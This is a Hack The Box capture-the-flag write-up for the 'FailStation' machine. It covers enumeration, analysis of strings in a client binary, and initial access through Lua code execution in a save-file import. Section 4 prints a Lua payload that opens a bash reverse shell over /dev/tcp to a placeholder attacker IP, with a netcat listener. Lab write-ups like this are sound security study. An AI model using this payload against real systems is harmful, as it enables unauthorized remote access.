# HTB — FailStation

## 1. Reconnaissance

### Nmap

Started with a full TCP port scan:

```bash
nmap -p- --min-rate 5000 -T4 -Pn 10.129.175.68
```

**Open ports:**

| Port | Service |
|---|---|
| 22/tcp | SSH |
| 80/tcp | HTTP |

### Directory Enumeration

Enumerated the web server using Gobuster:

```bash
gobuster dir -u http://10.129.175.68/ \
-w /usr/share/wordlists/dirb/common.txt
```

Discovered paths:

- `/assets/`
- `/css/`
- `/downloads/`
- `/errors/`
- `/index.html`

## 2. Web Application Analysis

The website exposed a downloadable client application named `failstation-client`.

I downloaded the binary and inspected it:

```bash
file failstation-client
sha256sum failstation-client
strings -n 8 failstation-client | grep -iE 'api|http|player|score|cookie'
```

The binary was identified as a stripped 64-bit ELF executable. Its embedded strings revealed useful application information.

**Discovered hostnames:**

- `failstation.htb`
- `fsn.failstation.htb`

**Interesting API endpoints:**

- `/api/signup`
- `/api/signin`
- `/api/catalog`
- `/api/purchase`
- `/api/saves/`

The client also contained references to `FS_WWW`, `FS_FSN`, and `ImportResult`.

This revealed a separate Cloud Save service that handled save-file imports and exports.

## 3. Cloud Save Service

The secondary service described itself as:

> FailStation Cloud Save Service. Your saves run on our servers so your progress syncs everywhere.

The service allowed users to import and export game save files through the FailStation client.

I investigated the import functionality and the save file format.

**Evidence — Cloud Save Import**

![FailStation Cloud Save import interface](images/01-cloud-import.png)

*The import interface used to submit the save file `flapital.prf`.*

## 4. Initial Access — Lua Code Execution

During the investigation of the save-import mechanism, I identified that imported data was processed using Lua.

This provided an opportunity to test whether the import functionality could execute attacker-controlled Lua code.

I used the following payload in the authorized HTB environment:

```lua
os.execute("bash -c 'bash -i >& /dev/tcp/YOUR_TUN0_IP/4444 0>&1'")
return { score = 0 }
```

Started a Netcat listener:

```bash
nc -lvnp 4444
```

After importing the crafted save file, I received a reverse shell.

**Initial access obtained as:**

```text
www-data
```

**Evidence — Initial Shell**

*Reverse shell obtained as `www-data` in `/srv/failstation/dist`.*

## 5. Post-Exploitation

After obtaining the initial shell, I began enumerating the application environment and its running services.

The next stage involved investigating the FailStation backend and identifying information that could help escalate privileges.

## 6. Privilege Escalation — fs-leaderboard

Further investigation of the application environment led to another shell running under the `fs-leaderboard` account.

```text
fs-leaderboard@failstation
```

I continued enumerating the account and its accessible files.

The `user.txt` file was located during this stage.

**Evidence — fs-leaderboard Shell**


*Shell running as `fs-leaderboard`, with `user.txt` located.*
<img width="1920" height="1140" alt="Screenshot 2026-12-30 163515" src="https://github.com/user-attachments/assets/509785c5-3882-41b6-b0f2-85a1f8adf08b" />

*And i guss we got root but something went wrong*

<img width="1920" height="1140" alt="Screenshot 2026-12-30 163515" src="https://github.com/user-attachments/assets/0606e10c-f820-4184-aaa8-e14259d2a8e5" />

## 7. Attack Chain Summary

```text
Nmap
  |
  v
Web Enumeration
  |
  v
Rust Client Analysis
  |
  v
Virtual Host Discovery
  |
  v
Cloud Save Service
  |
  v
Lua Injection
  |
  v
Initial Shell (www-data)
  |
  v
Backend Enumeration
  |
  v
fs-leaderboard
  |
  v
user.txt
```

## 8. Key Findings

| Finding | Description |
|---|---|
| Information Disclosure | Client binary exposed internal hostnames and API endpoints |
| Attack Surface | Separate Cloud Save service discovered |
| Remote Code Execution | Lua processing in the import functionality enabled command execution |
| Post-Exploitation | Additional application service account obtained |

## 9. Lessons Learned

- Always inspect downloadable client applications during web assessments.
- Strings and binary metadata can reveal hidden hostnames, API endpoints, and application behavior.
- File-import functionality should be treated as an attack surface.
- Embedded scripting engines require strict sandboxing and input validation.
- Post-exploitation enumeration can reveal additional attack paths between application services.

---

**Status:** Initial access and the `fs-leaderboard` stage documented. Root privilege escalation is not yet confirmed.
